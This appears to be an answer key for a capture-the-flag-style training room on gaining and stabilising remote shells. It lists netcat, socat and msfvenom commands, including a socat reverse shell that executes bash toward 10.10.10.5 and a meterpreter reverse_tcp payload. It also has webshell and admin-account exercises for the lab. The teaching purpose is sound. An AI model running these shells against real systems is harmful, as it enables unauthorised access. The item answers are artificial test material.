# What is a shell?
## Read and understand the introduction
**No answer needed**

# Tools
## Read the above and check out the links!
**No answer needed**

# Types of Shell
## Which type of shell connects back to a listening port on your computer, Reverse (R) or Bind (B)?
**R**

## You have injected malicious shell code into a website. Is the shell you receive likely to be interactive? (Y or N)
**N**

## When using a bind shell, would you execute a listener on the Attacker (A) or the Target (T)?
**T**

# Netcat
## Which option tells netcat to listen?
**-l**

## How would you connect to a bind shell on the IP address: 10.10.10.11 with port 8080?
**nc 10.10.10.11 8080**

# Netcat Shell Stabilisation
## How would you change your terminal size to have 238 columns?
**stty cols 238**

## What is the syntax for setting up a Python3 webserver on port 80?
**sudo python3 -m http.server 80**

# Socat
## How would we get socat to listen on TCP port 8080?
**tcp-l:8080**

# Socat Encrypted Shells
## What is the syntax for setting up an OPENSSL-LISTENER using the tty technique from the previous task? Use port 53, and a PEM file called "encrypt.pem"
**socat OPENSSL-LISTEN:53,cert=encrypt.pem,verify=0 FILE:`tty`,raw,echo=0**

## If your IP is 10.10.10.5, what syntax would you use to connect back to this listener?
**socat OPENSSL:10.10.10.5:53 EXEC:"bash -li",pty,stderr,sigint,setsid,sane**

# Common Shell Payloads
## What command can be used to create a named pipe in Linux?
**mkfifo**

## Look through the linked Payloads all the Things Reverse Shell Cheatsheet and familiarise yourself with the languages available.
**No answer needed**

# msfvenom
## Generate a staged reverse shell for a 64 bit Windows target, in a .exe format using your TryHackMe tun0 IP address and a chosen port.
**No answer needed**

## Which symbol is used to show that a shell is stageless?
**_**

## What command would you use to generate a staged meterpreter reverse shell for a 64bit Linux target, assuming your own IP was 10.10.10.5, and you were listening on port 443? The format for the shell is elf and the output filename should be shell
**msfvenom -p linux/x86/meterpreter/reverse_tcp -f elf -o shell LHOST=10.10.10.5 LPORT=443**

# Metasploit multi/handler
## What command can be used to start a listener in the background?
**exploit -j**

## If we had just received our tenth reverse shell in the current Metasploit session, what would be the command used to foreground it?
**sessions 10**

# WebShells
## Read the WebShells information.
**No answer needed**

# Next Steps
## Read the above information
**No answer needed**

# Practice and Examples
## Try uploading a webshell to the Linux box, then use the command: nc <LOCAL-IP> <PORT> -e /bin/bash to send a reverse shell back to a waiting listener on your own machine.
**No answer needed**

## Navigate to /usr/share/webshells/php/php-reverse-shell.php in Kali and change the IP and port to match your tun0 IP with a custom port. Set up a netcat listener, then upload and activate the shell.
**No answer needed**

## Log into the Linux machine over SSH using the credentials in task 14. Use the techniques in Task 8 to experiment with bind and reverse netcat shells.
**No answer needed**

## Practice reverse and bind shells using Socat on the Linux machine. Try both the normal and special techniques.
**No answer needed**

## Look through [Payloads all the Things](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md) and try some of the other reverse shell techniques. Try to analyse them and see why they work.
**No answer needed**

## Switch to the Windows VM. Try uploading and activating the php-reverse-shell. Does this work?
**No answer needed**

## Upload a webshell on the Windows target and try to obtain a reverse shell using Powershell.
**No answer needed**

## The webserver is running with SYSTEM privileges. Create a new user and add it to the "administrators" group, then login over RDP or WinRM.
**No answer needed**

## Experiment using socat and netcat to obtain reverse and bind shells on the Windows Target.
**No answer needed**

## Create a 64bit Windows Meterpreter shell using msfvenom and upload it to the Windows Target. Activate the shell and catch it with multi/handler. Experiment with the features of this shell.
**No answer needed**

## Create both staged and stageless meterpreter shells for either target. Upload and manually activate them, catching the shell with netcat -- does this work?
**No answer needed**

# Linux Practice Box
## No Answer Required
**No answer needed**

# Windows Practice Box
## No Answer Required 
**No answer needed**

